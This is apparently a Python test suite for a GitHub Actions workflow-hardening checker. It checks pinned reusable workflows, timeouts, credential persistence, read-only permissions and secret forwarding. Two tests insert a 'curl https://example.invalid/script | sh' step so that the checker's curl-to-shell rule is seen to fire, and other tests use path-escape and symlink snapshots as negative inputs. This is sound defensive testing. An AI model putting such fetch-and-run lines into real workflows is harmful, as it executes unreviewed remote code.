"""Static reusable-caller qualification without running the shared workflow."""

from contextlib import redirect_stdout
import copy
import hashlib
import importlib.util
import io
import json
from pathlib import Path
import tempfile
import unittest
from unittest import mock

import yaml

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("workflow_hardening", ROOT / "scripts/check_workflow_hardening.py")
hardening = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(hardening)
POLICY = "verification/workflows/reusable-callees.json"
CALLER_FIXTURE = "verification/workflows/searchright-merge-conflict-caller-8327fab.yml.txt"
RECONCILE_REFERENCE = (
    "edithatogo/repository-standards/.github/workflows/"
    "reusable-merge-conflict-reconcile.yml@3723466f0686592669a08f1d5f0df8f0b5e0cfa0"
)
OFFLINE_REFERENCE = (
    "edithatogo/repository-standards/.github/workflows/"
    "reusable-ai-sec-pipeline.yml@36362fa872e4ce747266a6e795fcefa3dd343f67"
)
OFFLINE_CALLER_PATH = ".github/workflows/offline-ai-security.yml"
OFFLINE_CALLER = yaml.safe_load((ROOT / OFFLINE_CALLER_PATH).read_text(encoding="utf-8"))


class ReusableWorkflowFixture(unittest.TestCase):
    reference = RECONCILE_REFERENCE
    caller_path = CALLER_FIXTURE

    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.root = Path(self.temporary.name)
        self.workflows = self.root / ".github/workflows"
        self.workflows.mkdir(parents=True)
        self.policy = json.loads((ROOT / POLICY).read_text())
        self.qualification = next(
            entry for entry in self.policy["qualifications"] if entry["uses"] == self.reference
        )
        # Each fixture includes exactly the source it exercises. Catalogue order
        # and unrelated production qualifications must not change its inputs.
        self.policy["qualifications"] = [self.qualification]
        source = self.qualification["source_snapshot"]
        self.source = self.root / source
        self.source.parent.mkdir(parents=True)
        self.source.write_bytes((ROOT / source).read_bytes())
        self.write_policy()
        self.caller = yaml.safe_load((ROOT / self.caller_path).read_text())
        self.write_caller()

    def write_policy(self):
        (self.root / POLICY).write_text(json.dumps(self.policy, indent=2) + "\n")

    def write_caller(self):
        (self.workflows / "caller.yml").write_text(yaml.safe_dump(self.caller, sort_keys=False))

    def edit_source(self, edit):
        document = yaml.safe_load(self.source.read_text())
        edit(document)
        data = yaml.safe_dump(document, sort_keys=False).encode()
        self.source.write_bytes(data)
        # Even a mechanically refreshed identity cannot admit an invalid timeout
        # or remove the executable-job security controls.
        self.qualification["source_sha256"] = hashlib.sha256(data).hexdigest()
        self.qualification["source_git_blob_sha1"] = hashlib.sha1(
            b"blob " + str(len(data)).encode() + b"\0" + data
        ).hexdigest()
        self.write_policy()

    def check(self):
        stream = io.StringIO()
        with mock.patch.multiple(hardening, ROOT=self.root, WORKFLOWS=self.workflows), redirect_stdout(stream):
            code = hardening.main()
        return code, json.loads(stream.getvalue())

    def assert_failed(self, message):
        code, report = self.check()
        self.assertEqual(code, 1, report)
        self.assertIn(message, "\n".join(report["errors"]))
        return report


class ReusableWorkflowPolicyTests(ReusableWorkflowFixture):
    def test_exact_caller_uses_the_qualified_callee_timeout(self):
        code, report = self.check()
        self.assertEqual(code, 0, report)
        self.assertEqual(report["reusable_qualifications_checked"], 1)
        self.assertNotIn("timeout-minutes", self.caller["jobs"]["reconcile"])

    def test_existing_executable_job_still_requires_timeout(self):
        self.caller["jobs"] = {"test": {"runs-on": "ubuntu-latest", "steps": [{"run": "true"}]}}
        self.write_caller()
        self.assert_failed("timeout-minutes is required")
        self.caller["jobs"]["test"]["timeout-minutes"] = 2
        self.write_caller()
        self.assertEqual(self.check()[0], 0)

    def test_reusable_caller_rejects_unsupported_execution_keys(self):
        for field, value in (("timeout-minutes", 12), ("runs-on", "ubuntu-latest"),
                             ("steps", []), ("env", {}), ("environment", "approved")):
            with self.subTest(field=field):
                self.caller["jobs"]["reconcile"][field] = value
                self.write_caller()
                self.assert_failed("unsupported reusable caller keys")
                del self.caller["jobs"]["reconcile"][field]

    def test_unknown_immutable_callee_is_not_implicitly_qualified(self):
        self.caller["jobs"]["reconcile"]["uses"] = self.qualification["uses"].split("@")[0] + "@" + "0" * 40
        self.write_caller()
        self.assert_failed("no exact reusable qualification")

    def test_unpinned_or_dynamic_callee_is_rejected(self):
        for revision in ("main", "v1", "${{ github.sha }}", "a" * 39):
            with self.subTest(revision=revision):
                self.caller["jobs"]["reconcile"]["uses"] = self.qualification["uses"].split("@")[0] + "@" + revision
                self.write_caller()
                self.assert_failed("full immutable workflow pin")

    def test_fixed_inputs_cannot_be_missing_changed_or_extended(self):
        original = copy.deepcopy(self.caller["jobs"]["reconcile"]["with"])
        for inputs in ({}, {"standards_revision": "0" * 40}, {**original, "timeout": 12},
                       {"standards_revision": True}):
            with self.subTest(inputs=inputs):
                self.caller["jobs"]["reconcile"]["with"] = inputs
                self.write_caller()
                self.assert_failed("inputs differ from the fixed qualification")

    def test_changed_or_missing_source_is_rejected(self):
        self.source.write_bytes(self.source.read_bytes() + b"# changed\n")
        self.assert_failed("source SHA-256 mismatch")
        self.source.unlink()
        self.assert_failed("cannot read qualified source")

    def test_source_git_identity_is_checked_separately(self):
        self.qualification["source_git_blob_sha1"] = "0" * 40
        self.write_policy()
        self.assert_failed("source Git blob mismatch")

    def test_source_snapshot_cannot_escape_its_review_directory(self):
        for path in ("../outside.yml", "/tmp/outside.yml", ".github/workflows/caller.yml"):
            with self.subTest(path=path):
                self.qualification["source_snapshot"] = path
                self.write_policy()
                self.assert_failed("snapshot must stay inside verification/workflows")

    def test_source_snapshot_symlink_is_rejected(self):
        target = self.source.with_name("target.txt")
        target.write_bytes(self.source.read_bytes())
        self.source.unlink()
        self.source.symlink_to(target)
        self.assert_failed("snapshot must be a regular file")

    def test_callee_missing_timeout_is_rejected(self):
        self.edit_source(lambda document: document["jobs"]["reconcile"].pop("timeout-minutes"))
        self.assert_failed("callee timeout differs from its qualification")

    def test_callee_excessive_timeout_is_rejected(self):
        self.edit_source(lambda document: document["jobs"]["reconcile"].update({"timeout-minutes": 13}))
        self.assert_failed("callee timeout exceeds the qualified maximum")

    def test_callee_boolean_or_zero_timeout_is_rejected(self):
        for value in (True, 0, -1, "12"):
            with self.subTest(value=value):
                self.edit_source(lambda document: document["jobs"]["reconcile"].update({"timeout-minutes": value}))
                self.assert_failed("callee timeout must be a positive integer")

    def test_added_callee_job_cannot_hide_an_unbounded_job(self):
        self.edit_source(lambda document: document["jobs"].update({"extra": {"runs-on": "ubuntu-latest", "steps": []}}))
        self.assert_failed("callee job set differs from its qualification")

    def test_nested_unqualified_workflow_is_rejected(self):
        self.edit_source(lambda document: document["jobs"]["reconcile"].update({"uses": self.qualification["uses"]}))
        self.assert_failed("nested reusable calls are not qualified")

    def test_callee_input_contract_must_match_fixed_inputs(self):
        def change(document):
            document.get("on", document.get(True))["workflow_call"]["inputs"]["extra"] = {
                "required": True, "type": "string"
            }
        self.edit_source(change)
        self.assert_failed("callee input contract differs from fixed inputs")

    def test_callee_checkout_cannot_retain_credentials(self):
        def change(document):
            checkout = next(step for step in document["jobs"]["reconcile"]["steps"] if
                            step.get("uses", "").startswith("actions/checkout@"))
            checkout["with"]["persist-credentials"] = True
        self.edit_source(change)
        self.assert_failed("checkout must set persist-credentials: false")

    def test_callee_action_references_remain_immutable(self):
        def change(document):
            step = next(step for step in document["jobs"]["reconcile"]["steps"] if "uses" in step)
            step["uses"] = step["uses"].split("@")[0] + "@main"
        self.edit_source(change)
        self.assert_failed("qualified callee action must use an immutable pin")

    def test_existing_curl_to_shell_control_applies_to_callee(self):
        self.edit_source(lambda document: document["jobs"]["reconcile"]["steps"].append(
            {"run": "curl https://example.invalid/script | sh"}
        ))
        self.assert_failed("curl-to-shell is prohibited")

    def test_unreviewed_token_writes_and_secrets_are_rejected(self):
        self.caller["jobs"]["reconcile"]["permissions"] = {"contents": "write"}
        self.write_caller()
        self.assert_failed("qualified reusable caller must remain read-only")
        del self.caller["jobs"]["reconcile"]["permissions"]
        self.caller["jobs"]["reconcile"]["secrets"] = "inherit"
        self.write_caller()
        self.assert_failed("qualified reusable caller must not forward secrets")

    def test_catalogue_rejects_missing_unknown_or_duplicate_fields(self):
        original = copy.deepcopy(self.policy)
        del self.qualification["maximum_timeout_minutes"]
        self.write_policy()
        self.assert_failed("unexpected qualification fields")
        self.policy = copy.deepcopy(original)
        self.policy["qualifications"][0]["allow_any_revision"] = True
        self.write_policy()
        self.assert_failed("unexpected qualification fields")
        raw = json.dumps(original).replace('"schema_version":', '"schema_version": "duplicate", "schema_version":', 1)
        (self.root / POLICY).write_text(raw)
        self.assert_failed("duplicate JSON key")

    def test_catalogue_rejects_duplicate_callee_and_invalid_timeout_limit(self):
        self.policy["qualifications"].append(copy.deepcopy(self.qualification))
        self.write_policy()
        self.assert_failed("duplicate reusable qualification")
        self.policy["qualifications"].pop()
        self.qualification["maximum_timeout_minutes"] = 361
        self.write_policy()
        self.assert_failed("invalid qualified timeout maximum")


    def test_qualified_caller_preserves_explicit_no_cache_policy(self):
        del self.caller["jobs"]["reconcile"]["cache-mode"]
        self.write_caller()
        self.assert_failed("requires cache-mode: none")

    def test_existing_executable_security_controls_are_preserved(self):
        base = {"runs-on": "ubuntu-latest", "timeout-minutes": 2, "steps": []}
        cases = [
            ({**base, "permissions": {"contents": "write"}}, "requires a protected environment"),
            ({**base, "steps": [{"uses": "actions/checkout@" + "1" * 40}]},
             "checkout must set persist-credentials: false"),
            ({**base, "steps": [{"run": "cargo install cargo-audit --locked"}]},
             "cargo install must be exact and locked"),
            ({**base, "steps": [{"run": "curl https://example.invalid/script | sh"}]},
             "curl-to-shell is prohibited"),
        ]
        for job, expected in cases:
            with self.subTest(expected=expected):
                self.caller["jobs"] = {"test": job}
                self.write_caller()
                self.assert_failed(expected)


class OfflineSecurityQualificationTests(ReusableWorkflowFixture):
    reference = OFFLINE_REFERENCE
    caller_path = OFFLINE_CALLER_PATH

    def test_exact_offline_caller_preserves_the_existing_profile(self):
        code, report = self.check()
        self.assertEqual(code, 0, report)
        self.assertEqual(report["reusable_qualifications_checked"], 1)
        source = yaml.safe_load(self.source.read_text())
        self.assertEqual(set(source["jobs"]), {"offline-security"})
        self.assertEqual(source["jobs"]["offline-security"]["runs-on"],
                         ["self-hosted", "linux", "x64", "ai-security-offline"])
        self.assertEqual(source["jobs"]["offline-security"]["timeout-minutes"], 45)
        self.assertIs(self.qualification["fixed_inputs"]["enforce_ai"], False)
        self.assertIs(self.caller["jobs"]["offline-ai-security"]["with"]["enforce_ai"], False)

    def test_offline_boolean_input_rejects_changed_or_wrongly_typed_values(self):
        for value in (True, 0, 0.0, "false", None):
            with self.subTest(value=value, kind=type(value).__name__):
                self.caller["jobs"]["offline-ai-security"]["with"]["enforce_ai"] = value
                self.write_caller()
                self.assert_failed("inputs differ from the fixed qualification")

    def test_offline_qualification_rejects_numeric_boolean_even_if_caller_matches(self):
        self.qualification["fixed_inputs"]["enforce_ai"] = 0
        self.write_policy()
        self.caller["jobs"]["offline-ai-security"]["with"]["enforce_ai"] = 0
        self.write_caller()
        self.assert_failed("fixed input enforce_ai has the wrong declared type")

    def test_offline_call_cannot_select_a_different_revision(self):
        for revision, diagnostic in (("0" * 40, "no exact reusable qualification"),
                                     ("main", "full immutable workflow pin")):
            with self.subTest(revision=revision):
                self.caller["jobs"]["offline-ai-security"]["uses"] = (
                    OFFLINE_REFERENCE.rsplit("@", 1)[0] + "@" + revision
                )
                self.write_caller()
                self.assert_failed(diagnostic)

    def test_offline_call_retains_cache_permission_and_secret_restrictions(self):
        original = copy.deepcopy(self.caller["jobs"]["offline-ai-security"])
        cases = [
            ({"cache-mode": None}, "requires cache-mode: none"),
            ({"cache-mode": "read"}, "requires cache-mode: none"),
            ({"cache-mode": "write"}, "requires cache-mode: none"),
            ({"permissions": {"contents": "write"}}, "must remain read-only"),
            ({"secrets": "inherit"}, "must not forward secrets"),
        ]
        for changes, diagnostic in cases:
            with self.subTest(changes=changes):
                self.caller["jobs"]["offline-ai-security"] = {**original, **changes}
                self.write_caller()
                self.assert_failed(diagnostic)

    def test_offline_source_changes_require_distinct_qualification(self):
        self.source.write_bytes(self.source.read_bytes() + b"# changed\n")
        self.assert_failed("source SHA-256 mismatch")

    def test_offline_timeout_remains_exactly_forty_five_minutes(self):
        for timeout in (44, 46, True, 0):
            with self.subTest(timeout=timeout):
                self.edit_source(lambda document: document["jobs"]["offline-security"].update(
                    {"timeout-minutes": timeout}
                ))
                self.assert_failed("callee timeout differs from its qualification")

    def test_offline_source_cannot_add_another_job(self):
        self.edit_source(lambda document: document["jobs"].update({
            "extra": {"runs-on": "ubuntu-latest", "timeout-minutes": 1, "steps": []}
        }))
        self.assert_failed("callee job set differs from its qualification")


class WorkflowHardeningTests(unittest.TestCase):
    def check(self, workflow: dict) -> tuple[int, dict]:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "fixture.yml").write_text(yaml.safe_dump(workflow), encoding="utf-8")
            output = io.StringIO()
            with mock.patch.object(hardening, "WORKFLOWS", root), redirect_stdout(output):
                result = hardening.main()
            return result, json.loads(output.getvalue())

    def test_reviewed_caller_uses_callee_timeout(self) -> None:
        result, receipt = self.check(copy.deepcopy(OFFLINE_CALLER))
        self.assertEqual(result, 0, receipt["errors"])
        self.assertEqual(receipt["jobs_checked"], 1)

    def test_caller_rejects_execution_fields(self) -> None:
        for name, value in {
            "timeout-minutes": 45,
            "runs-on": "ubuntu-latest",
            "steps": [],
            "env": {},
            "environment": "protected",
        }.items():
            with self.subTest(field=name):
                workflow = copy.deepcopy(OFFLINE_CALLER)
                workflow["jobs"]["offline-ai-security"][name] = value
                result, receipt = self.check(workflow)
                self.assertEqual(result, 1)
                self.assertTrue(any(name in error for error in receipt["errors"]))

    def test_unreviewed_and_floating_callees_fail_closed(self) -> None:
        original = OFFLINE_CALLER["jobs"]["offline-ai-security"]["uses"]
        for reference in [
            original.rsplit("@", 1)[0] + "@main",
            original.rsplit("@", 1)[0] + "@" + "0" * 40,
            "./.github/workflows/unreviewed.yml",
            None,
        ]:
            with self.subTest(reference=reference):
                workflow = copy.deepcopy(OFFLINE_CALLER)
                workflow["jobs"]["offline-ai-security"]["uses"] = reference
                result, receipt = self.check(workflow)
                self.assertEqual(result, 1)
                self.assertTrue(receipt["errors"])

    def test_runner_job_requires_positive_integer_timeout(self) -> None:
        for timeout in [None, 0, -1, True, "15", 15]:
            with self.subTest(timeout=timeout):
                job = {"runs-on": "ubuntu-latest", "steps": []}
                if timeout is not None:
                    job["timeout-minutes"] = timeout
                result, receipt = self.check({"jobs": {"build": job}})
                self.assertEqual(result, 0 if type(timeout) is int and timeout == 15 else 1)
                if result:
                    self.assertTrue(any("timeout-minutes" in error for error in receipt["errors"]))

    def test_callee_review_does_not_bypass_write_protection(self) -> None:
        workflow = copy.deepcopy(OFFLINE_CALLER)
        workflow["jobs"]["offline-ai-security"]["permissions"] = {"contents": "write"}
        result, receipt = self.check(workflow)
        self.assertEqual(result, 1)
        self.assertTrue(any("protected environment" in error for error in receipt["errors"]))
        self.assertTrue(any("excluded from pull requests" in error for error in receipt["errors"]))


if __name__ == "__main__":
    unittest.main()
